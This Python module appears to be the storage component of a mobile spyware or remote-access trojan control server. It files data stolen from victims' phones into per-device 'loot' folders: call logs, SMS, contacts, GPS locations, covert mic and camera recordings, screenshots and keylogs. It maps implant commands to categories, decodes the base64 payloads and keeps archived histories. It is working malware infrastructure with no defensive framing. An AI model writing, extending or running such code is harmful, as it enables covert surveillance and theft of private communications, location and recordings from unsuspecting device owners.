"""
Dynamic Per-Device Storage & Media Organization Manager.
Categorizes device exfiltrations into dedicated semantic directories:
  - calls/      : Call logs and call history
  - messages/   : SMS logs and text dumps
  - contacts/   : Contact address book dumps
  - location/   : GPS & network location fixes
  - audio/      : Ambient & mic recordings (.amr, .m4a, .mp3, .wav)
  - images/     : Camera snapshots, screenshots & gallery files (.jpg, .png)
  - video/      : Camera & screen recordings (.mp4, .mkv)
  - system/     : System settings, keylogs, notifications, app lists, adb toggles
"""

import re
import json
import base64
import shutil
import logging
from pathlib import Path
from datetime import datetime, timezone
from typing import Optional, Tuple, Any, Dict

try:
    from src.core.config import LOOT_DIR
except (ImportError, ModuleNotFoundError):
    from core.config import LOOT_DIR  # type: ignore

try:
    from src.vault import db
except (ImportError, ModuleNotFoundError):
    try:
        from . import db
    except (ImportError, ModuleNotFoundError, ValueError):
        import db  # type: ignore

logger = logging.getLogger("dronzer_storage")


class DeviceStorageManager:
    """Manages dynamic per-device directory creation and intelligent media decoding."""

    def __init__(self, base_loot_dir: Path = LOOT_DIR):
        self.base_dir = Path(base_loot_dir)
        self.base_dir.mkdir(parents=True, exist_ok=True)

    def sanitize_id(self, device_id: str) -> str:
        """Sanitizes device ID to be safe for filesystem folder names."""
        clean = re.sub(r'[^a-zA-Z0-9_\-\.]', '_', str(device_id).strip())
        return clean or "UNKNOWN_DEVICE"

    def get_device_folder(self, device_id: str) -> Path:
        """Returns or creates the root folder for a specific device."""
        folder = self.base_dir / self.sanitize_id(device_id)
        folder.mkdir(parents=True, exist_ok=True)
        return folder

    def get_subfolder(self, device_id: str, subfolder_name: str) -> Path:
        """Dynamically creates and returns a specific semantic subfolder for a device."""
        folder = self.get_device_folder(device_id) / subfolder_name
        folder.mkdir(parents=True, exist_ok=True)
        return folder

    def _determine_category(self, command: str, file_name: Optional[str] = None, raw_bytes: Optional[bytes] = None) -> Tuple[str, str]:
        """
        Determines the semantic subfolder (category) and default file extension.
        Returns (folder_name, default_extension).
        """
        clean_cmd = command.lower().removeprefix("!").strip()
        fn = (file_name or "").lower()

        # 1. Audio detection (.amr, .arm, .m4a, .mp3, .wav, .aac, .3gp, .ogg, .opus)
        if (
            (raw_bytes and raw_bytes.startswith(b"#!AMR"))
            or any(fn.endswith(ext) for ext in (".amr", ".arm", ".m4a", ".mp3", ".wav", ".aac", ".3gp", ".ogg", ".opus"))
            or clean_cmd in ("audio", "stop4", "record_audio")
        ):
            ext = ".amr" if (raw_bytes and raw_bytes.startswith(b"#!AMR")) or fn.endswith(".amr") or fn.endswith(".arm") else ".m4a"
            return "audio", ext

        # 2. Image detection (.jpg, .png, .webp, .gif)
        if (
            (raw_bytes and (raw_bytes.startswith(b"\xff\xd8\xff") or raw_bytes.startswith(b"\x89PNG") or raw_bytes.startswith(b"GIF")))
            or any(fn.endswith(ext) for ext in (".jpg", ".jpeg", ".png", ".webp", ".gif"))
            or clean_cmd in ("c1", "c2", "monster", "ss", "getimg", "take_photo", "screenshot")
        ):
            ext = ".png" if (raw_bytes and raw_bytes.startswith(b"\x89PNG")) or fn.endswith(".png") else ".jpg"
            return "images", ext

        # 3. Video detection (.mp4, .mkv, .webm)
        if (
            any(fn.endswith(ext) for ext in (".mp4", ".mkv", ".webm", ".avi", ".3gp"))
            or clean_cmd in ("stop1", "stop2", "scam", "ssc", "record_cam", "screen_record")
        ):
            return "video", ".mp4"

        # 4. Calls
        if clean_cmd in ("calllogs", "calls", "call_log") or "call" in fn:
            return "calls", ".txt"

        # 5. Messages / SMS
        if clean_cmd in ("sms", "messages", "sms_dump", "sms_log") or "sms" in fn:
            return "messages", ".txt"

        # 6. Contacts
        if clean_cmd in ("contacts", "contact") or "contact" in fn:
            return "contacts", ".txt"

        # 7. Location
        if clean_cmd in ("location", "gps", "loc") or "loc" in fn:
            return "location", ".txt"

        # 8. Gallery
        if clean_cmd in ("gallery", "medialist", "media_scan") or "gallery" in fn:
            return "gallery", ".txt"

        # 9. Pings & Heartbeats
        if clean_cmd in ("ping", "pong") or "ping" in fn or "pong" in fn:
            return "pings", ".txt"

        # 10. System & Everything Else (sys_get, adb_toggle, permissions, logs, notifs)
        return "system", ".txt"

    def save_ping(self, device_id: str, ping_content: Any) -> Tuple[str, str, int]:
        """
        Stores device heartbeat ping/pong keepalive messages in a dedicated separate file
        (loot/{device_id}/pings.txt) instead of storing in the system folder.
        Appends each ping event with timestamp into pings.txt.
        Returns (relative_file_path, text_entry, file_size_bytes).
        """
        device_folder = self.get_device_folder(device_id)
        ping_file = device_folder / "pings.txt"

        if isinstance(ping_content, (dict, list)):
            entry_str = json.dumps(ping_content, ensure_ascii=False)
        else:
            entry_str = str(ping_content).strip()

        now_iso = datetime.now(timezone.utc).isoformat()
        log_line = f"[{now_iso}] {entry_str}\n"

        try:
            with open(ping_file, "a", encoding="utf-8") as f:
                f.write(log_line)
            size_bytes = ping_file.stat().st_size
        except Exception as e:
            logger.error(f"Failed to append to pings.txt for {device_id}: {e}")
            size_bytes = len(log_line.encode("utf-8"))

        clean_device = self.sanitize_id(device_id)
        rel_path = f"loot/{clean_device}/pings.txt"
        logger.debug(f"Recorded ping for {device_id} in {rel_path}")
        return rel_path, log_line.strip(), size_bytes

    def save_payload_media(
        self,
        device_id: str,
        command: str,
        output_type: str,
        output_content: Any,
        file_name: Optional[str] = None
    ) -> Tuple[Optional[str], str, int]:
        """
        Parses payload content, decodes base64 when present, organizes into semantic directories,
        saves to filesystem, and logs metadata in SQLite.
        Returns (relative_file_path, output_text_summary, file_size_bytes).
        """
        device_folder = self.sanitize_id(device_id)
        timestamp_str = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S_%f")[:19]
        clean_cmd = command.lower().removeprefix("!").strip()

        # Check if content is a Base64 string
        raw_bytes: Optional[bytes] = None
        decoded_text: Optional[str] = None

        if isinstance(output_content, str):
            clean_str = output_content.strip()
            if "," in clean_str and len(clean_str) > 30:
                clean_str = clean_str.split(",", 1)[1].strip()

            # Attempt Base64 decode if string looks like encoded payload
            if len(clean_str) > 20 and not clean_str.startswith("---") and not clean_str.startswith("[+"):
                try:
                    padded = clean_str + ("=" * ((4 - len(clean_str) % 4) % 4))
                    candidate_bytes = base64.b64decode(padded)
                    if len(candidate_bytes) > 4:
                        raw_bytes = candidate_bytes
                        # Check if decoded bytes represent clean UTF-8 text (e.g. SMS logs, contacts)
                        try:
                            text_candidate = candidate_bytes.decode("utf-8")
                            # If decoded text contains standard printable characters, treat as text
                            if any(k in text_candidate for k in ("From:", "Date:", "Type:", "Name:", "Phone:", "Lat:", "City:", "Package:")):
                                decoded_text = text_candidate
                        except UnicodeDecodeError:
                            decoded_text = None
                except Exception:
                    raw_bytes = None

        # Determine category and extension
        category, default_ext = self._determine_category(command, file_name, raw_bytes)

        # Route pings & heartbeats to separate pings.txt file
        if category == "pings" or clean_cmd in ("ping", "pong"):
            return self.save_ping(device_id, output_content)

        target_dir = self.get_subfolder(device_id, category)

        # Determine latest reference filename and timestamped historical filename
        if file_name:
            # If uploaded file was named .arm, fix extension to .amr
            safe_fn = file_name.replace(".arm", ".amr")
            latest_name = safe_fn
            base_stem = Path(safe_fn).stem
            base_ext = Path(safe_fn).suffix
            timestamped_name = f"{base_stem}_{timestamp_str}{base_ext}"
        else:
            latest_name = f"{clean_cmd}{default_ext}"
            timestamped_name = f"{clean_cmd}_{timestamp_str}{default_ext}"

        latest_file = target_dir / latest_name
        timestamped_file = target_dir / timestamped_name
        rel_path = f"loot/{device_folder}/{category}/{latest_name}"

        # 1. Archive previous/older output if latest_file already exists on disk
        if latest_file.exists():
            try:
                stat = latest_file.stat()
                if stat.st_size > 0:
                    mtime_dt = datetime.fromtimestamp(stat.st_mtime, tz=timezone.utc)
                    mtime_str = mtime_dt.strftime("%Y%m%d_%H%M%S")
                    older_archived_name = f"{latest_file.stem}_{mtime_str}{latest_file.suffix}"
                    older_archived_path = target_dir / older_archived_name

                    if not older_archived_path.exists():
                        shutil.copy2(latest_file, older_archived_path)
                        logger.debug(
                            f"Archived older output for device {device_id}: loot/{device_folder}/{category}/{older_archived_name}"
                        )
                        older_rel = f"loot/{device_folder}/{category}/{older_archived_name}"
                        db.record_media_upload(
                            device_id=device_id,
                            command=command,
                            media_type=category.rstrip("s"),
                            file_name=older_archived_name,
                            file_path=older_rel,
                            file_size_bytes=stat.st_size,
                            timestamp=mtime_dt.isoformat(),
                        )

                    # Also store in history/ subfolder for hierarchical organization
                    history_dir = target_dir / "history"
                    history_dir.mkdir(parents=True, exist_ok=True)
                    history_file = history_dir / older_archived_name
                    if not history_file.exists():
                        shutil.copy2(latest_file, history_file)
            except Exception as e:
                logger.warning(f"Error preserving older output for {device_id}: {e}")

        # Case A: Binary Media (Audio, Images, Video)
        if raw_bytes and category in ("audio", "images", "video"):
            try:
                # Write to latest reference file (new output)
                latest_file.write_bytes(raw_bytes)
                # Write to timestamped history file (permanent snapshot)
                timestamped_file.write_bytes(raw_bytes)
                # Backup into history/ folder
                history_dir = target_dir / "history"
                history_dir.mkdir(parents=True, exist_ok=True)
                (history_dir / timestamped_name).write_bytes(raw_bytes)

                size_bytes = len(raw_bytes)
                media_type = category.rstrip("s")  # audio, image, video
                db.record_media_upload(device_id, command, media_type, latest_name, rel_path, size_bytes)
                logger.info(f"Saved {category:<8} │ {rel_path} ({size_bytes} B)")
                return rel_path, f"[Saved {category.capitalize()}: {latest_name}]", size_bytes
            except Exception as e:
                logger.error(f"Failed to write binary {category} file for {device_id}: {e}")

        # Case B: Decoded Human-Readable Text (e.g. Base64 encoded SMS logs, contacts, call logs)
        if decoded_text is not None:
            try:
                # Write to latest reference file (new output)
                latest_file.write_text(decoded_text, encoding="utf-8")
                # Write to timestamped history file (permanent snapshot)
                timestamped_file.write_text(decoded_text, encoding="utf-8")
                # Backup into history/ folder
                history_dir = target_dir / "history"
                history_dir.mkdir(parents=True, exist_ok=True)
                (history_dir / timestamped_name).write_text(decoded_text, encoding="utf-8")

                size_bytes = len(decoded_text.encode("utf-8"))
                db.record_media_upload(device_id, command, category, latest_name, rel_path, size_bytes)
                logger.info(f"Saved {category:<8} │ {rel_path} ({size_bytes} B) [decoded]")
                return rel_path, decoded_text, size_bytes
            except Exception as e:
                logger.error(f"Failed to write decoded text for {device_id}: {e}")

        # Case C: Direct Text Content (already readable or status string)
        text_str = str(output_content)
        try:
            # Write to latest reference file (new output)
            latest_file.write_text(text_str, encoding="utf-8")
            # Write to timestamped history file (permanent snapshot)
            timestamped_file.write_text(text_str, encoding="utf-8")
            # Backup into history/ folder
            history_dir = target_dir / "history"
            history_dir.mkdir(parents=True, exist_ok=True)
            (history_dir / timestamped_name).write_text(text_str, encoding="utf-8")

            size_bytes = len(text_str.encode("utf-8"))
            db.record_media_upload(device_id, command, category, latest_name, rel_path, size_bytes)
            logger.info(f"Saved {category:<8} │ {rel_path} ({size_bytes} B)")
            return rel_path, text_str, size_bytes
        except Exception as e:
            logger.error(f"Failed to write text file for {device_id}: {e}")
            return None, text_str, len(text_str)

    def get_device_loot_summary(self, device_id: str) -> Dict[str, Any]:
        """
        Scans loot directory for a specific device and returns a complete structured inventory
        distinguishing between the latest/current output and older archived historical outputs.
        """
        device_folder = self.get_device_folder(device_id)
        clean_dev = self.sanitize_id(device_id)

        if not device_folder.exists():
            return {
                "device_id": device_id,
                "device_folder": clean_dev,
                "loot_path": f"loot/{clean_dev}",
                "total_files": 0,
                "categories": {},
            }

        categories: Dict[str, Any] = {}
        total_files = 0

        # Scan each semantic category subfolder
        for cat_dir in sorted(device_folder.iterdir()):
            if not cat_dir.is_dir() or cat_dir.name.startswith("."):
                continue

            cat_name = cat_dir.name
            latest_entry: Optional[Dict[str, Any]] = None
            older_entries: list = []

            # Gather files in category directory
            for f in sorted(cat_dir.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
                if f.is_file():
                    total_files += 1
                    stat = f.stat()
                    mtime_iso = datetime.fromtimestamp(stat.st_mtime, tz=timezone.utc).isoformat()
                    file_info = {
                        "name": f.name,
                        "size_bytes": stat.st_size,
                        "modified_at": mtime_iso,
                        "rel_path": f"loot/{clean_dev}/{cat_name}/{f.name}",
                        "url": f"/loot/{clean_dev}/{cat_name}/{f.name}",
                    }

                    # If file has timestamp pattern in stem (e.g. calllogs_20261110_095716), it's older/history
                    if re.search(r'_\d{8}_\d{4,6}', f.stem) or re.search(r'_\d{10,13}', f.stem):
                        older_entries.append(file_info)
                    else:
                        if latest_entry is None:
                            latest_entry = file_info
                        else:
                            older_entries.append(file_info)

            # Check history subfolder if present
            history_dir = cat_dir / "history"
            if history_dir.exists() and history_dir.is_dir():
                for hf in sorted(history_dir.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
                    if hf.is_file():
                        total_files += 1
                        hstat = hf.stat()
                        hmtime_iso = datetime.fromtimestamp(hstat.st_mtime, tz=timezone.utc).isoformat()
                        # Avoid duplicates if already listed
                        if not any(e["name"] == hf.name for e in older_entries):
                            older_entries.append({
                                "name": hf.name,
                                "size_bytes": hstat.st_size,
                                "modified_at": hmtime_iso,
                                "rel_path": f"loot/{clean_dev}/{cat_name}/history/{hf.name}",
                                "url": f"/loot/{clean_dev}/{cat_name}/history/{hf.name}",
                            })

            categories[cat_name] = {
                "category": cat_name,
                "latest": latest_entry,
                "older_outputs": older_entries,
                "total_count": (1 if latest_entry else 0) + len(older_entries),
            }

        # Check root device folder files (like pings.txt)
        root_files = []
        for rf in device_folder.iterdir():
            if rf.is_file():
                rstat = rf.stat()
                rmtime_iso = datetime.fromtimestamp(rstat.st_mtime, tz=timezone.utc).isoformat()
                root_files.append({
                    "name": rf.name,
                    "size_bytes": rstat.st_size,
                    "modified_at": rmtime_iso,
                    "rel_path": f"loot/{clean_dev}/{rf.name}",
                    "url": f"/loot/{clean_dev}/{rf.name}",
                })

        return {
            "device_id": device_id,
            "device_folder": clean_dev,
            "loot_path": f"loot/{clean_dev}",
            "total_files": total_files,
            "categories": categories,
            "root_files": root_files,
        }

    def archive_existing_loot_files(self):
        """
        One-time auto-archival for any existing files in loot/ so that
        historical outputs from previous runs are permanently archived as older outputs.
        """
        if not self.base_dir.exists():
            return

        for dev_dir in self.base_dir.iterdir():
            if not dev_dir.is_dir() or dev_dir.name.startswith("."):
                continue

            for cat_dir in dev_dir.iterdir():
                if not cat_dir.is_dir() or cat_dir.name.startswith("."):
                    continue

                for f in cat_dir.iterdir():
                    if f.is_file():
                        # If file is a base file without timestamp (e.g. calllogs.txt)
                        if not re.search(r'_\d{8}_\d{4,6}', f.stem) and not re.search(r'_\d{10,13}', f.stem):
                            try:
                                stat = f.stat()
                                mtime_dt = datetime.fromtimestamp(stat.st_mtime, tz=timezone.utc)
                                mtime_str = mtime_dt.strftime("%Y%m%d_%H%M%S")
                                older_name = f"{f.stem}_{mtime_str}{f.suffix}"
                                older_path = cat_dir / older_name

                                if not older_path.exists():
                                    shutil.copy2(f, older_path)
                                    logger.debug(f"Auto-archived legacy loot file: {older_path}")

                                history_dir = cat_dir / "history"
                                history_dir.mkdir(parents=True, exist_ok=True)
                                hist_path = history_dir / older_name
                                if not hist_path.exists():
                                    shutil.copy2(f, hist_path)
                            except Exception as e:
                                logger.debug(f"Legacy archive notice for {f}: {e}")


# Global storage manager instance
storage_manager = DeviceStorageManager()
storage_manager.archive_existing_loot_files()
